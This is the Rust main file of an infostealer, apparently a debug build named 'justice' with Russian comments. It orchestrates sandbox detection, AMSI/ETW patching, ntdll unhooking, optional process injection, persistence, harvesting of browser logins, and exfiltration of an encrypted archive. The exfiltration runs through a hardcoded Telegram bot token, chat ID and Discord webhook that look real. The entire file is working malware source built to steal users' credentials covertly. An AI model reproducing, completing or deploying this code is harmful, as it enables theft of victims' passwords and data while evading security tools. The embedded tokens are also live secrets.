// rust | src/main.rs | runtime: Win/macOS/Android | цель: оркестратор v1.6.1 (debug)
mod extractor;
mod archiver;
mod exfil;
mod persistence;
mod dpapi;
mod browser;
mod system;
mod evasion;
mod syscall;
mod inject;
mod anti_vm;

use std::thread;
use std::time::Duration;

// ===== ТУМБЛЕР ДЕБАГА =====
// false = НЕ инжектиться, работать в своём процессе (для теста сбора+отправки)
// true  = включённая инъекция (боевой режим)
const INJECT_ENABLED: bool = false;

const FALLBACK_BOT_TOKEN: &str = "8899678335:AAH0tvu5MZ0IrtvMZ-9WSNZWLQdQoXPK0Pg";
const FALLBACK_CHAT_ID: &str = "347867032";
const FALLBACK_DISCORD_WH: &str = "https://discord.com/api/webhooks/1582882197554335814/_PHTxqm6anzcAkuWgkNacogscG2Mfaw8DedxFhxCJ5vIEewCftM0mctd_LmOg4zKk0YL";
const FALLBACK_C2_URL: &str = "";
const C2_CONFIG_URL: &str = "";

// Лог в temp
pub fn log(msg: &str) {
    let path = std::env::temp_dir().join("justice.log");
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    let line = format!("[{}] {}\n", ts, msg);
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&path) {
        use std::io::Write;
        let _ = f.write_all(line.as_bytes());
    }
}

#[derive(serde::Deserialize, Debug)]
struct Config {
    bot_token: String,
    chat_id: String,
    #[serde(default)]
    discord_webhook: String,
    #[serde(default)]
    c2_url: String,
}

fn fetch_config() -> Config {
    if !C2_CONFIG_URL.is_empty() {
        match ureq::get(C2_CONFIG_URL).timeout(Duration::from_secs(5)).call() {
            Ok(resp) => {
                if let Ok(c) = resp.into_json::<Config>() {
                    log("config: loaded from C2");
                    return c;
                }
            }
            Err(e) => log(&format!("config: C2 error {}", e)),
        }
    }
    log("config: using fallback");
    Config {
        bot_token: FALLBACK_BOT_TOKEN.to_string(),
        chat_id: FALLBACK_CHAT_ID.to_string(),
        discord_webhook: FALLBACK_DISCORD_WH.to_string(),
        c2_url: FALLBACK_C2_URL.to_string(),
    }
}

fn main() {
    log("=== justice start ===");
    thread::sleep(Duration::from_secs(3));

    if extractor::is_sandboxed() {
        log("sandbox detected, exit");
        std::process::exit(0);
    }
    log("env check passed");

    #[cfg(windows)]
    {
        let a = evasion::patch_amsi();
        let e = evasion::patch_etw();
        let n = evasion::unhook_ntdll();
        log(&format!("evasion amsi={} etw={} ntdll={}", a, e, n));
    }

    #[cfg(windows)]
    if INJECT_ENABLED {
        let current_name = std::env::current_exe()
            .ok()
            .and_then(|p| p.file_name().map(|n| n.to_string_lossy().to_string()))
            .unwrap_or_default();
        log(&format!("inject check: current={}", current_name));
        if current_name.to_lowercase() != "explorer.exe" {
            if inject::self_inject() {
                log("inject success, exiting original");
                std::process::exit(0);
            }
            log("inject failed, continuing in own process");
        }
    }

    let config = fetch_config();
    persistence::establish();
    log("persistence set");

    let bot_token = config.bot_token.clone();
    let chat_id = config.chat_id.clone();
    let discord_wh = config.discord_webhook.clone();
    let c2 = config.c2_url.clone();

    thread::spawn(move || {
        log("gather start");
        let data = extractor::gather_all();
        let browsers = data.get("browsers").and_then(|b| b.as_array()).map(|a| a.len()).unwrap_or(0);
        let logins = data.get("browsers")
            .and_then(|b| b.as_array())
            .map(|arr| arr.iter().filter_map(|b| b.get("logins").and_then(|l| l.as_array()).map(|a| a.len())).sum::<usize>())
            .unwrap_or(0);
        log(&format!("gather done: browsers={} logins={}", browsers, logins));

        match archiver::create_encrypted_zip(&data) {
            Some(path) => {
                log(&format!("archive created: {}", path));
                let ok = exfil::send(&bot_token, &chat_id, &discord_wh, &c2, &path);
                log(&format!("exfil result: {}", ok));
                let _ = std::fs::remove_file(&path);
            }
            None => log("archive FAILED (None)"),
        }
    });

    log("main waiting 30s");
    thread::sleep(Duration::from_secs(30));
    log("=== justice end ===");
}